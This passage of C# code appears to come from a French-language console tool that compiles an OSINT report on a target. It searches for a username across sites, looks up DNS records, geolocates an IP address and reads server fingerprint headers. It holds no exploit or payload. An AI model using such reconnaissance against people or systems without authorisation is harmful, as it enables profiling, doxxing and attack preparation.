                for(int i=0;i<uurls.Length;i++) { int ix=i; utasks[ix]=Task.Factory.StartNew(()=>{try{HttpWebRequest rq=(HttpWebRequest)WebRequest.Create(uurls[ix]);rq.Method="GET";rq.Timeout=8000;rq.UserAgent="QuickCMD/7.0";rq.AllowAutoRedirect=false;using(HttpWebResponse rp=(HttpWebResponse)rq.GetResponse()){uc[ix]=(int)rp.StatusCode;}}catch(WebException wx){if(wx.Response!=null)uc[ix]=(int)((HttpWebResponse)wx.Response).StatusCode;else uc[ix]=-2;}catch{uc[ix]=-3;}finally{ud[ix]=true;}});}
                int ld=0; while(ld<uurls.Length){int d=0;for(int i=0;i<uurls.Length;i++)if(ud[i])d++;if(d!=ld){Console.SetCursorPosition(0,Console.CursorTop-1);Console.WriteLine("    "+d+"/"+uurls.Length);ld=d;}Thread.Sleep(100);}
                Task.WaitAll(utasks);
                report+="\n=== USERNAME SEARCH ===\n";
                for(int i=0;i<uurls.Length;i++) { if(uc[i]==200) report+="[TROUVE] "+unames[i]+" "+uurls[i]+"\n"; }
                report+="\n";
            }
            // Email
            if(target.Contains("@")||target.Contains(".")) {
                Console.WriteLine("\n  [2/4] Intelligence Email/Domaine...");
                string domain=target.Contains("@")?target.Split('@')[1]:target;
                report+="\n=== EMAIL/DOMAIN INTELLIGENCE ===\nCible: "+target+"\nDomaine: "+domain+"\n\n";
                try { System.Net.IPAddress[] addrs=System.Net.Dns.GetHostAddresses(domain); report+="IP: "; foreach(System.Net.IPAddress a in addrs) report+=a+" "; report+="\n"; } catch { report+="IP: resolution echouee\n"; }
                string mx=RunNslookup("MX",domain); string[] mxL=mx.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
                foreach(string l in mxL) { if(l.Contains("mail exchanger")) report+="MX: "+l.Trim()+"\n"; }
                string ns=RunNslookup("NS",domain); string[] nsL=ns.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
                foreach(string l in nsL) { if(l.Contains("nameserver")) report+="NS: "+l.Trim()+"\n"; }
                report+="\nLinks: https://whois.com/whois/"+domain+"\n";
            }
            // IP
            Console.WriteLine("\n  [3/4] IP Intelligence...");
            string ip=target;
            try { System.Net.IPAddress.Parse(ip);
                try { WebClient wc=new WebClient(); wc.Headers.Add("User-Agent","QuickCMD/7.0");
                    string json=wc.DownloadString("http://ip-api.com/json/"+ip+"?fields=status,country,regionName,city,zip,lat,lon,isp,org,as,proxy,hosting");
                    report+="\n=== IP INTELLIGENCE ===\n"; string[] lines=json.Replace("\"","").Replace("{","").Replace("}","").Split(',');
                    foreach(string l in lines) { string[] kv=l.Split(':'); if(kv.Length==2) report+="  "+kv[0].Trim()+": "+kv[1].Trim()+"\n"; }
                } catch { report+="\nIP: requete echouee\n"; }
            } catch { report+="\nIP: non applicable\n"; }
            // Web
            Console.WriteLine("\n  [4/4] Web Fingerprinting...");
            string wurl=target.StartsWith("http")?target:"https://"+target;
            try { HttpWebRequest req=(HttpWebRequest)WebRequest.Create(wurl); req.Method="GET"; req.Timeout=10000; req.UserAgent="QuickCMD/7.0"; req.AllowAutoRedirect=true;
                using(HttpWebResponse resp=(HttpWebResponse)req.GetResponse()) {
                    report+="\n=== WEB FINGERPRINTING ===\nURL: "+wurl+"\nStatus: "+(int)resp.StatusCode+" "+resp.StatusCode+"\nServer: "+resp.Server+"\n";
                    for(int i=0;i<resp.Headers.Count;i++) { string k=resp.Headers.GetKey(i); if(k=="X-Powered-By"||k=="X-AspNet-Version"||k=="CF-RAY"||k=="Server") report+=k+": "+resp.Headers.Get(i)+"\n"; }
                }
            } catch(Exception ex) { report+="\nWeb: "+ex.Message+"\n"; }
            Console.Clear(); DrawTitle("RAPPORT COMPLET - "+target);
            Console.WriteLine("\n  Rapport genere avec "+report.Length+" caracteres.\n");
            LogOSINT("Full Report",target,report.Length+" chars");
            OSINTSave(report,"fullreport_"+target.Replace(".","_").Replace("@","_at_"));
            Any();
        }
    }
}
